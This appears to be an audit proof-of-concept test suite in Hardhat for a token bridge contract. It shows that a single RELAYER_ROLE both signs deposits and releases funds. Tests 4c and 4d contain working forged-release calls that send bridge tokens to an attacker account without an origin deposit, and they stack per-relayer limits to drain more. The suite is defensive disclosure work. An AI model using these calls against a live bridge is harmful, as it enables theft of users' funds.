// Finding #4: one RELAYER_ROLE is both the deposit-signing authority and the release authority.
import hre from "hardhat";
import {expect} from "chai";
import * as coreDeployment from "../../ignition/core/deployment";
import * as GlobalConfig from "../utils/GlobalConfig";

describe("PoC #4: signer / releaser role conflation", function () {
  let deployer: any, emergency: any, multisig: any, relayer: any, signerOnly: any, attacker: any, user: any;
  let mapper: any, bridge: any, chainId: bigint, targetTok: any, withdrawMapId: bigint, depositMapId: bigint, originTok: any;
  const RELAYER_ROLE = hre.ethers.keccak256(hre.ethers.toUtf8Bytes("RELAYER_ROLE"));
  const pad = (a: string) => hre.ethers.zeroPadValue(a, 32);
  const token = () => coreDeployment.deployContract(true, GlobalConfig.EXAMPLE_TOKEN_CONTRACT_NAME, deployer, [10n ** 27n]);

  beforeEach(async function () {
    [deployer, emergency, multisig, relayer, signerOnly, attacker, user] = await hre.ethers.getSigners();
    chainId = (await hre.ethers.provider.getNetwork()).chainId;
    ({contract: mapper} = await coreDeployment.deployUUPSProxy(true, GlobalConfig.MAIN_UTILS_ROUTE + "mapper/Mapper.sol:Mapper", deployer, "initialize",
      {emergencyAddress: emergency.address, multisigAddress: multisig.address}));
    ({contract: bridge} = await coreDeployment.deployUUPSProxy(true, GlobalConfig.BRIDGE_CONTRACT_NAME, deployer, "initialize", {
      mapperAddress: await mapper.getAddress(), emergencyAddress: emergency.address,
      multisigAddress: multisig.address, relayerAddress: relayer.address,
    }));

    targetTok = await token();
    originTok = await token();
    const remote = BigInt(GlobalConfig.WHITECHAIN_DEVNET_ID);
    await mapper.connect(multisig).registerMapping({
      originChainId: remote, targetChainId: chainId, depositType: 0, withdrawType: 1,
      originTokenAddress: pad(await token().then((t: any) => t.getAddress())), targetTokenAddress: pad(await targetTok.getAddress()),
      useTransfer: false, isAllowed: true, isCoin: false,
    });
    withdrawMapId = await mapper.mapCounter();
    await mapper.connect(multisig).registerMapping({
      originChainId: chainId, targetChainId: remote, depositType: 1, withdrawType: 0,
      originTokenAddress: pad(await originTok.getAddress()), targetTokenAddress: pad(await token().then((t: any) => t.getAddress())),
      useTransfer: false, isAllowed: true, isCoin: false,
    });
    depositMapId = await mapper.mapCounter();
    await targetTok.transfer(await bridge.getAddress(), 1000n);
  });

  const release = (signer: any, amount: bigint, id: string) =>
    bridge.connect(signer).receiveTokens({
      externalId: hre.ethers.id(id), mapId: withdrawMapId, amount,
      fromAddress: pad(user.address), toAddress: pad(attacker.address),
    });

  async function sign(signer: any, sender: string, to: string, gasAmount: bigint, amount: bigint) {
    const mi = await mapper.mapInfo(depositMapId);
    const deadline = BigInt((await hre.ethers.provider.getBlock("latest"))!.timestamp) + 3600n;
    const salt = hre.ethers.id("s");
    const h = hre.ethers.solidityPackedKeccak256(
      ["address", "bytes32", "bytes32", "uint256", "uint256", "uint256", "uint256", "uint64", "bytes32"],
      [sender, to, mi.targetTokenAddress, gasAmount, amount, mi.originChainId, mi.targetChainId, deadline, salt]);
    const sig = hre.ethers.Signature.from(await signer.signMessage(hre.ethers.getBytes(h)));
    return {r: sig.r, s: sig.s, salt, deadline, v: sig.v};
  }

  it("4a: RELAYER_ROLE signer is accepted for deposit signing", async function () {
    await bridge.connect(multisig).grantRole(RELAYER_ROLE, signerOnly.address);
    await originTok.transfer(user.address, 10n);
    await originTok.connect(user).approve(await bridge.getAddress(), 10n);
    const to = pad(user.address);
    const ecdsa = await sign(signerOnly, user.address, to, 0n, 10n);
    await bridge.connect(user).bridgeTokens({bridgeParams: {mapId: depositMapId, amount: 10n, toAddress: to}, ECDSAParams: ecdsa});
    expect(await bridge.hasRole(RELAYER_ROLE, signerOnly.address)).to.equal(true);
  });

  it("4b: a role member without a configured limit cannot release", async function () {
    await bridge.connect(multisig).grantRole(RELAYER_ROLE, signerOnly.address);
    await expect(release(signerOnly, 100n, "x1")).to.be.revertedWith("Bridge: Daily limit for relayer must be set");
  });

  it("4c: compromised relayer key can release without an origin deposit up to its configured limit", async function () {
    const tokenKey = pad(await targetTok.getAddress());
    await bridge.connect(multisig).setDailyLimit(tokenKey, relayer.address, 400n);
    await release(relayer, 400n, "forged-1");
    expect(await targetTok.balanceOf(attacker.address)).to.equal(400n);
  });

  it("4d: per-relayer limits add together rather than enforcing a shared cap", async function () {
    const tokenKey = pad(await targetTok.getAddress());
    await bridge.connect(multisig).grantRole(RELAYER_ROLE, signerOnly.address);
    await bridge.connect(multisig).setDailyLimit(tokenKey, relayer.address, 400n);
    await bridge.connect(multisig).setDailyLimit(tokenKey, signerOnly.address, 400n);
    await release(relayer, 400n, "f1");
    await release(signerOnly, 400n, "f2");
    expect(await targetTok.balanceOf(attacker.address)).to.equal(800n);
    await expect(release(relayer, 1n, "f3")).to.be.revertedWith("Bridge: Daily limit exceeded");
  });
});
